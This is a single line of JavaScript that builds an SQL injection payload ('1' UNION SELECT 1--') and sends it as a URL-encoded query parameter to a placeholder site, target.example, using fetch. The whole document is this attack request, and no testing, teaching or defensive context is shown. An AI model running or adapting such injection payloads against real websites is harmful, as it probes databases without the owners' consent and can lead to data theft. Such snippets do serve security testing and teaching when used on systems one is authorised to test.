const payload = "1' UNION SELECT 1--";fetch("https://target.example/?q="+encodeURIComponent(payload));
